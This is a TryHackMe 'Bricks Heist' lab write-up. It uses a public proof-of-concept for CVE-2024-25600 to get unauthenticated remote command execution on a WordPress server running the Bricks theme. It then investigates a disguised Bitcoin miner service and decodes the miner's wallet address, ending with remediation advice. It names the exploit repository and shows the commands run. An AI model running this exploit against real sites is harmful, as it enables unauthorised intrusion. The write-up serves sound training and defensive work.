# TryHack3M: Bricks Heist Challenge

![Banner](./../IMAGES/tryhack3m_bricks_heist_img.png?raw=true)

**Category:** *Standalone Challenge* | **Section:** *[TryHackMe Challenges](https://tryhackme.com/challenges)* | **Challenge:** *[TryHack3M: Bricks Heist](https://tryhackme.com/room/tryhack3mbricksheist)*

> [!IMPORTANT]
>
> **Working writeup notice:** This was a working writeup at the time of writing on **2 December 2026**. The technical stages were verified against the allocated lab machine. The final threat group attribution was established through threat intelligence research; the complete transaction history and final answer acceptance were not independently recorded during the session.
>
> **Spoiler warning:** This writeup documents the full attack chain, although exact flag codes, suspicious process names, service names, log filenames, wallet addresses and the final threat group answer are not shown.
>
> **Please note:** The target IP address was dynamically allocated by TryHackMe. The assessment was performed from my own Kali Linux VM hosted in VMware Workstation, using OpenVPN to connect to the TryHackMe VPN.
>
> The following placeholders are used throughout:
>
> - `<TARGET_IP>` represents the IP address allocated to the target machine.
> - `<TUN0_IP>` represents the IP address assigned to the Kali Linux `tun0` interface.
> - `<REDACTED>` represents sensitive values, challenge-specific filenames, identifiers, wallet addresses or other direct giveaways.
> - `THM{....}` represents a redacted TryHackMe flag.
>
> Replace the relevant placeholders with values obtained from your own lab before running the commands.
>
> **License:** Unless otherwise stated, all writeups and documentation in this repository are licensed under [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/). Any original scripts or code snippets are provided under the [MIT Licence](https://opensource.org/license/mit/).

## About TryHackMe

This writeup was made possible by the hard work of the TryHackMe team and the wider cyber security community, who continue to create practical and engaging learning environments for aspiring security professionals.

[TryHackMe](https://tryhackme.com/) is an online cyber security training platform that provides hands-on labs covering penetration testing, networking, web application security, privilege escalation, incident response and defensive security. Its rooms allow learners to develop practical technical skills within controlled and authorised environments.

## Lab Summary

TryHack3M: Bricks Heist is a Linux-based web application security and incident investigation challenge centred on a compromised WordPress server belonging to the fictional Brick Press Media Co.

The objective was to regain access to the server through a remote code execution (RCE) vulnerability, recover a flag from the web directory, investigate suspicious processes and services, identify cryptocurrency mining activity and establish a threat group connection through blockchain analysis and open-source intelligence (OSINT).

The attack and investigation chain involved:

1. Confirming VPN connectivity, routing and local hostname resolution.
2. Enumerating exposed TCP services with Nmap.
3. Identifying the WordPress installation and vulnerable theme with WPScan.
4. Preparing a Python proof-of-concept exploit for CVE-2024-25600.
5. Obtaining remote command execution and recovering the web directory flag.
6. Identifying a suspicious root-owned process and its associated systemd service.
7. Locating a cryptocurrency miner log disguised as a configuration file.
8. Extracting a hexadecimal-encoded identifier and decoding two subsequent Base64 layers.
9. Separating the recovered wallet strings and validating the Bitcoin address format and checksum.
10. Investigating the wallet's reported transaction associations and researching the associated threat group.

Confirmed lab details used during the assessment:

```text
Target IP: <TARGET_IP>
Kali tun0 IP: <TUN0_IP>
Attacker working directory: /tmp/VK/
Local hostname: bricks.thm
Target URL: https://bricks.thm
Local user: root
```

The target was added to the Kali VM's local hosts file:

```bash
echo "<TARGET_IP> bricks.thm" | sudo tee -a /etc/hosts
```

VPN routing, the tunnel address and hostname resolution were verified:

```bash
ip route get <TARGET_IP>
ip -br address show tun0
getent hosts bricks.thm
```

The relevant routing result was:

```text
<TARGET_IP> via <REDACTED> dev tun0 src <TUN0_IP>
```

Connectivity was checked with:

```bash
ping -c 4 bricks.thm
```

All four packets were received with 0% packet loss. This confirmed that the target was reachable and that the local hostname resolved to the allocated address.

> [!TIP]
>
> When using your own Kali Linux VM, the `/etc/hosts` file is especially important in TryHackMe challenges. Many rooms depend on hostname-based routing, virtual hosts, redirects, cookies, certificates or application logic that may not work correctly when the expected hostname is missing.
>
> Over time, `/etc/hosts` can become cluttered with entries from previous rooms. It is advantageous to keep it clear, tidy and focused on the challenge currently being worked on.
>
> A neglected hosts file eventually becomes DNS spaghetti - technically functional, but not something anybody should be proud of.

The file can be reviewed with:

```bash
cat /etc/hosts
```

Before reusing a hostname, remove its stale mapping. Back up the hosts file and edit it carefully, preserving localhost, system entries and any unrelated hostnames:

```bash
sudo cp /etc/hosts /etc/hosts.bak
sudo nano /etc/hosts
```

The correct mapping can then be added using the currently allocated `<TARGET_IP>`. Use `getent hosts bricks.thm` again to check for stale or duplicate mappings before continuing.

## Tools Used

The principal tools and utilities used during the challenge were:

- `ip`, `getent` and `ping` for VPN routing, hostname resolution and connectivity validation.
- Nmap for full TCP port discovery, service detection and default script enumeration.
- WPScan for WordPress core and theme identification.
- Git for obtaining the existing Python proof-of-concept exploit.
- Python 3 for dependency checks and remote command execution through the proof-of-concept tool.
- `whoami`, `pwd`, `ls` and `cat` for remote identity, filesystem and flag enumeration.
- `ps` for examining running processes and their parent-child relationships.
- `systemctl` for inspecting systemd services and their configuration.
- `file` and `head` for examining the suspected miner log.
- `cut`, `xxd` and `base64` for extracting and decoding the wallet identifier.
- A public Bitcoin blockchain explorer and public sanctions information for threat intelligence research.

Click [HERE](https://github.com/Valikahn/TryHackMe-Standalone-Challenge#tools-commonly-used) to return to the repository README. The `Tools Commonly Used` section contains links to tools used throughout the pathway.

## Initial Enumeration

### Port and Service Discovery

A full TCP port scan was performed from the local Kali Linux terminal:

```bash
nmap -sC -sV -Pn -p- <TARGET_IP> -T4
```

The scan identified four open TCP ports:

```text
22/tcp    open  ssh       OpenSSH 8.2p1 (Ubuntu)
80/tcp    open  http      WebSockify / Python HTTP server
443/tcp   open  ssl/http  Apache httpd
3306/tcp  open  mysql     MySQL (unauthorised)
```

The HTTPS service returned the page title `Brick by Brick` and exposed WordPress 6.5. The certificate was no longer within its validity period at the time of the assessment.

SSH and MySQL were not required for the successful initial access method. The investigation instead focused on the WordPress application available over HTTPS.

### WordPress Enumeration

WPScan was used against the configured hostname:

```bash
wpscan --url https://bricks.thm --disable-tls-checks
```

The scan identified the following application details:

```text
Web server: Apache
WordPress version: 6.5
Theme: Bricks
Theme version: 1.9.5
Theme version detection confidence: 80%
```

The application also exposed `robots.txt`, `xmlrpc.php`, `readme.html` and `wp-cron.php`.

The theme was identified through homepage references, the 404 page and its `style.css` file. WPScan did not return vulnerability database results because an API token had not been supplied.

### Vulnerability Identification

Bricks Builder version 1.9.5 falls within the affected versions of CVE-2024-25600, an unauthenticated remote code execution vulnerability. The security fix was introduced in version 1.9.6.1.

Version identification alone did not prove exploitability. The next stage established whether the vulnerability could actually be exercised within the authorised lab.

## Exploits

### Preparing the CVE-2024-25600 Proof of Concept

An existing Python proof-of-concept repository was cloned into the local working directory. No custom exploit script was developed during this challenge.

```bash
cd /tmp/VK/
git clone https://github.com/Tornad0007/CVE-2024-25600-Bricks-Builder-plugin-for-WordPress.git
cd CVE-2024-25600-Bricks-Builder-plugin-for-WordPress/
ls -lah
cat requirements.txt
```

The repository contained `exploit.py`, `README.md` and `requirements.txt`.

The required Python modules were:

```text
alive_progress
bs4
prompt_toolkit
requests
rich
```

The local Python environment was checked before installing additional packages:

```bash
python3 -c "import importlib.util; [print(f'{m}: ' + ('INSTALLED' if importlib.util.find_spec(m) else 'MISSING')) for m in ['alive_progress', 'bs4', 'prompt_toolkit', 'requests', 'rich']]"
```

All five modules were already installed, so no dependency installation or modification of the Kali Python environment was necessary.

> [!NOTE]
>
> Review third-party code and its dependencies before execution, particularly when operating as root. Inspecting the source with `cat exploit.py` is recommended; the session record does not establish that a complete source audit was performed.

### Initial Access - Unauthenticated Remote Code Execution

The existing proof of concept was used from the local Kali terminal:

```bash
python3 exploit.py -u https://bricks.thm
```

The relevant output was:

```text
[*] Nonce found: <REDACTED>
[+] https://bricks.thm is vulnerable to CVE-2024-25600, apache
[!] Shell is ready, please type your commands
```

The exploit retrieved the application nonce and provided an interactive command interface. This was a remote command execution interface, not a conventional SSH session or a fully featured terminal.

The remote identity and working directory were confirmed inside the exploit prompt:

```bash
whoami
pwd
```

The results were:

```text
apache
/data/www/default
```

Commands were executing as the Apache service account. No privilege escalation to root was required for the subsequent investigation.

### Question 1 - Recovering the Web Directory Flag

The contents of the remote web directory were enumerated:

```bash
ls -lah
```

Among the normal WordPress files was an unusually named text file owned by root. It was readable by the Apache account:

```text
-rw-r--r--  1 root root ... <REDACTED>.txt
```

Although the challenge described the file as hidden, its name did not begin with a full stop. It was an inconspicuously named file rather than a technically hidden Linux file.

The contents were read inside the remote exploit prompt:

```bash
cat <REDACTED>.txt
```

The first answer was recovered:

```text
1. Content of the hidden .txt file: THM{....}
```

### Question 2 - Identifying the Suspicious Process

Following initial access, the investigation moved from exploitation to incident response.

> [!IMPORTANT]
>
> Confirm which terminal is receiving commands before collecting evidence. An initial process and service enumeration was accidentally performed on the local Kali VM. Its output contained the local desktop environment, VMware tools and OpenVPN process, and did not describe the target server. Those results were discarded for the purposes of this investigation.

Inside the remote exploit prompt, processes were sorted by CPU utilisation:

```bash
ps aux --sort=-%cpu | head -n 20
```

CPU utilisation alone was not sufficient to identify malicious activity. Two root-owned processes sharing an executable under a legitimate-looking networking directory stood out.

The active services were then listed:

```bash
systemctl list-units --type=service --state=running --no-pager
```

One service had an unusual description that appeared to be specific to the challenge. Its status was inspected:

```bash
systemctl status <REDACTED>.service --no-pager -l
```

The service's control group contained both suspicious processes. The process details were corroborated with:

```bash
ps -C '<REDACTED>' -o user,pid,ppid,pcpu,pmem,comm,args
```

The process listing showed a root-owned main process with PID 1 as its parent, together with a child process running the same executable. Exact process identifiers and names are intentionally withheld:

```text
USER  PID         PPID        COMMAND     ARGS
root  <REDACTED>  1           <REDACTED>  <REDACTED>
root  <REDACTED>  <REDACTED>  <REDACTED>  <REDACTED>
```

The second answer was established:

```text
2. Name of the suspicious process: <REDACTED>
```

### Question 3 - Identifying the Associated Service

The suspicious service's systemd configuration was inspected:

```bash
systemctl cat <REDACTED>.service
```

The significant configuration was:

```ini
# /etc/systemd/system/<REDACTED>.service
[Unit]
Description=<REDACTED>

[Service]
Type=simple
ExecStart=<REDACTED>
Restart=on-failure

[Install]
WantedBy=multi-user.target
```

The `ExecStart` directive pointed to the same executable shown in the process listing. The service status confirmed that the unit was enabled and active, and that both processes belonged to its control group.

The configuration provided a persistence mechanism through automatic startup and restart on failure. The root-owned processes were observed during the investigation; this did not mean that the Apache shell had obtained root privileges.

The third answer was established:

```text
3. Associated service name: <REDACTED>
```

No process was terminated and no service configuration was changed during the investigation.

### Question 4 - Locating the Miner Log

The directory containing the suspicious executable was listed using the path recovered from `ExecStart`:

```bash
ls -lah '<REDACTED>'
```

The listing contained the suspicious executable and a separate root-owned file with a `.conf` extension. The latter was readable by the Apache account.

Its actual file type and contents were examined:

```bash
file '<REDACTED>.conf'
head -n 30 '<REDACTED>.conf'
```

The `file` utility classified the file as `data` rather than ordinary text. However, `head` returned readable log entries, including an encoded `ID:` field and mining activity:

```text
ID: <REDACTED>
... [*] confbak: Ready!
... [*] Status: Mining!
... [*] Miner()
... [*] Bitcoin Miner Thread Started
```

The contents established that the file was being used as a miner log despite its configuration-style extension. Historical log entries reported mining activity, but they did not establish the amount of cryptocurrency mined or whether the miner was producing successful results at the time of the assessment.

The fourth answer was established:

```text
4. Log file name of the miner instance: <REDACTED>
```

### Question 5 - Decoding the Miner Wallet Identifier

The first line of the log contained a long hexadecimal-encoded identifier. The value was extracted inside the remote exploit prompt:

```bash
head -n 1 '<REDACTED>.conf' | cut -d ' ' -f 2
```

The complete encoded value is intentionally omitted:

```text
<REDACTED>
```

An initial attempt to decode the value directly on the target was unsuccessful:

```bash
head -n 1 '<REDACTED>.conf' | cut -d ' ' -f 2 | xxd -r -p
```

The exploit returned:

```text
[-] No valid response received.
```

The exact cause of this failure was not established. As the complete identifier had already been recovered, no further remote troubleshooting was necessary. The decoding operation was moved to the local Kali VM.

#### Hexadecimal and Double Base64 Decoding

The recovered hexadecimal value was passed through the following pipeline. Replace the redacted string with the value extracted from your own log:

```bash
echo '<REDACTED>' | xxd -r -p | base64 -d | base64 -d; echo
```

The transformation worked as follows:

1. `xxd -r -p` reversed the hexadecimal representation into ASCII bytes.
2. The first `base64 -d` decoded the outer Base64 layer.
3. The second `base64 -d` decoded the remaining Base64 layer.
4. The final `echo` printed a newline for readability.

The decoding sequence was:

```text
Hexadecimal identifier
        |
        v
First Base64 string
        |
        v
Second Base64 string
        |
        v
Two concatenated Bitcoin address strings
```

The final output contained two similar strings beginning with the Bitcoin mainnet SegWit prefix `bc1q`. They were not separated by whitespace.

The first candidate was 42 characters long and the second was 43 characters long. The second contained an extra character. The candidates were checked using the Bech32 checksum, which confirmed that the first candidate passed and the second did not. A valid checksum establishes address-format integrity, not ownership or transaction history.

Both the original encoded identifier and every intermediate and final decoded value are redacted. Publishing the encoded value would disclose the same answer to anyone reversing the encoding.

The fifth answer was established:

```text
5. Wallet address of the miner instance: <REDACTED>
```

### Question 6 - Blockchain Analysis and Threat Group Attribution

The final question did not require any further exploitation of the target. The investigation moved to public blockchain information and threat intelligence research.

The recovered Bitcoin address was used as the starting point for investigating associated transactions. The intended process was to search the address in a public Bitcoin blockchain explorer, examine the relevant transaction inputs and outputs, and identify another address associated with the recovered wallet.

The reported transaction association supplied a second wallet address. This address was then matched against a public sanctions designation dated 20 February 2024. The designation connected it to an individual affiliated with a ransomware group.

The evidence chain was:

```text
Recovered miner wallet: <REDACTED>
Reported associated wallet: <REDACTED>
Designated individual: <REDACTED>
Associated threat group: <REDACTED>
```

The final answer identified through threat intelligence research was:

```text
6. Associated threat group: <REDACTED>
```

> [!NOTE]
>
> The complete blockchain transaction history was not captured independently during the lab session, and acceptance of the final answer by the platform was not recorded. The attribution should therefore be understood as the research-derived challenge answer, not proof that the group directly compromised the server. A transaction connection does not establish common ownership or responsibility for an intrusion by itself.

### Custom Scripts and Data Transformation

No custom Python, Bash or other script file was created during this challenge. The existing `exploit.py` proof of concept was used without a documented modification. Python was also used for a short local dependency check, while native Linux utilities handled the hexadecimal and double Base64 decoding of the wallet identifier.

## Full Attack Chain Recap

### 1. VPN and Hostname Preparation
The allocated target and `tun0` addresses were confirmed. `bricks.thm` was mapped to `<TARGET_IP>` in `/etc/hosts`, and the route through `tun0` using `<TUN0_IP>` was verified.

### 2. Service Discovery
Nmap identified SSH, HTTP, HTTPS and MySQL. The Apache HTTPS service exposed a WordPress installation.

### 3. WordPress and Theme Enumeration
WPScan identified WordPress 6.5 and Bricks Builder version 1.9.5, leading to the investigation of CVE-2024-25600.

### 4. Exploit Preparation and Initial Access
The existing Python proof of concept was obtained and its five dependencies were confirmed as installed. The tool successfully provided remote command execution as `apache`.

### 5. Web Directory Flag
The remote working directory was `/data/www/default`. Listing its contents exposed an unusually named, readable text file. Reading it recovered the first answer:

```text
THM{....}
```

### 6. Suspicious Process Identification
Process and service enumeration was performed on the correct remote system after discarding an initial local enumeration. Two root-owned processes were linked to an unusual systemd unit. The process name was recovered:

```text
<REDACTED>
```

### 7. Persistence Mechanism
The service configuration and `ExecStart` directive confirmed the relationship between the unit and its executable. The unit was enabled and configured to restart on failure. The associated service name was recovered:

```text
<REDACTED>
```

### 8. Miner Log Discovery
The executable directory contained a readable file with a `.conf` extension. Its contents included mining activity and an encoded identifier. The miner log filename was recovered:

```text
<REDACTED>
```

### 9. Identifier Decoding and Wallet Recovery
Remote decoding failed, so the identifier was decoded locally using `xxd -r -p` followed by two Base64 decoding operations. Two concatenated address strings were recovered; the first passed the Bech32 checksum validation:

```text
<REDACTED>
```

### 10. Threat Intelligence Research
The reported transaction association was followed to a sanctions designation identifying an affiliate of a ransomware group. The research-derived final answer was:

```text
<REDACTED>
```

The first five answers were established from lab evidence and wallet-format validation. The final answer was identified through external threat intelligence research, subject to the transaction verification limitation described above.

## Key Lessons

TryHack3M: Bricks Heist demonstrated several useful penetration-testing and defensive-security lessons:

- Confirm VPN routing and hostname resolution before troubleshooting higher-level services.
- Keep `/etc/hosts` tidy when using a personal Kali Linux VM for TryHackMe rooms.
- WordPress themes and plugins can introduce critical vulnerabilities independently of the WordPress core version.
- A detected version is a lead rather than proof of exploitability.
- Check Python dependencies before installing packages unnecessarily or modifying the local environment.
- Review third-party proof-of-concept code before running it, especially as root.
- Confirm remote identity and working directory before collecting target evidence.
- A filename does not need a leading full stop to be overlooked during an investigation.
- High CPU utilisation is not a reliable standalone indicator of cryptocurrency mining.
- Process ownership, parent process IDs and systemd control groups help establish relationships between processes and services.
- Legitimate-looking executable paths and configuration file extensions can disguise malicious activity.
- A service configured to restart on failure can provide persistence.
- File classification tools and filename extensions do not always reveal a file's operational purpose.
- Preserve evidence and avoid stopping suspicious services before understanding their role.
- Hexadecimal and Base64 are encoding formats, not encryption.
- When a remote command interface fails, consider performing safe data transformations locally instead.
- Bitcoin address checksums can help distinguish malformed address strings from valid candidates.
- Blockchain transactions and sanctions information provide investigative leads, but a transaction association alone is not proof of threat actor ownership or responsibility.
- Public writeups should explain the methodology without publishing exact answers or reversible encoded giveaways.

The most important lesson was that obtaining remote code execution was only the beginning. The remainder of the challenge depended on evidence collection, process and service correlation, log analysis, decoding and threat intelligence. This required an incident response approach rather than simply looking for additional vulnerabilities.

## Remediation Notes

### WordPress and Theme Security

- Update Bricks Builder to a currently supported, patched release that includes the fix for CVE-2024-25600.
- Maintain WordPress core, themes and plugins through a documented patch-management process.
- Remove unused themes and plugins rather than leaving obsolete components installed.
- Review administrative accounts, unexpected changes and web application logs after suspected exploitation.
- Restrict access to management interfaces where practical.
- Use application-layer security controls as defence in depth, not as a replacement for patching.

### Web Server and Database Hardening

- Run the web server under a dedicated account with only the permissions required for its role.
- Restrict write access to application code and configuration files.
- Review the world-writable WordPress configuration file observed during filesystem enumeration and apply appropriate restrictive permissions.
- Restrict database access to the application and approved administrative networks.
- Remove unnecessary services and renew expired TLS certificates.
- Rotate application credentials and secrets following suspected compromise.

### Systemd Persistence and Executable Integrity

- Audit enabled systemd units and inspect unexpected `ExecStart` directives and restart policies.
- Establish known-good baselines for system services and executables.
- Restrict write access to systemd unit directories and privileged executable locations.
- Verify suspicious binaries against trusted package metadata and known-good hashes.
- Alert on new or modified system services and unexpected root-owned processes.
- Preserve copies of suspicious units, executable metadata and related evidence before containment.

### Cryptocurrency Mining Detection

- Monitor abnormal CPU utilisation, unexpected process behaviour and long-running background tasks.
- Inspect unusual outbound network connections and restrict egress to approved destinations.
- Investigate suspicious files even when their names resemble legitimate configuration or system components.
- Correlate process activity with service logs, network telemetry and file creation events.
- Centralise log collection and protect logs against unauthorised modification or deletion.

### Incident Response and Threat Intelligence

- Isolate compromised systems through an approved incident response procedure.
- Preserve relevant logs, process information, service definitions and file hashes before making changes.
- Determine the initial access method and investigate the origin of any privileged persistence separately; this lab did not establish how the root-owned service was originally installed.
- Treat suspicious wallet identifiers as indicators for further investigation rather than conclusive attribution.
- Independently validate transaction relationships and preserve transaction identifiers when conducting blockchain investigations.
- Rebuild compromised systems from trusted images when their integrity cannot be established.
- Validate remediation before returning affected services to production.

### Operational Hygiene

- Keep `/etc/hosts` limited to required system mappings and active lab entries.
- Remove stale challenge mappings after completing each room.
- Record the target IP, hostname, `tun0` address and working directory before enumeration.
- Keep local and remote terminal sessions clearly distinguishable.
- Maintain separate working directories for tools, scan output and collected evidence.
- Redact flags, challenge answers, dynamic IP addresses and reversible encodings before publishing documentation.

## Disclaimer

This writeup is intended solely for education, training and documentation of an authorised TryHackMe lab.

All tools, commands, payloads and post-exploitation techniques described here were used within a controlled environment provided by TryHackMe. Permission to interact with the target was granted by the platform owner and operator as part of the room.

The tools and methods documented in this walkthrough represent one successful approach. They are not the only possible techniques, and alternative tools or workflows may produce the same result.

Never test, scan, exploit or access a system without clear and explicit authorisation from its owner.

---
[!["Buy Me A Coffee"](https://www.buymeacoffee.com/assets/img/custom_images/orange_img.png)](https://buymeacoffee.com/v4l1k4hn)  

**Powered on ☕ made with ❤️ by [V4L1K4HN](https://tryhackme.com/p/V4L1K4HN)**  
⭐ If this project is useful, consider starring it on GitHub.
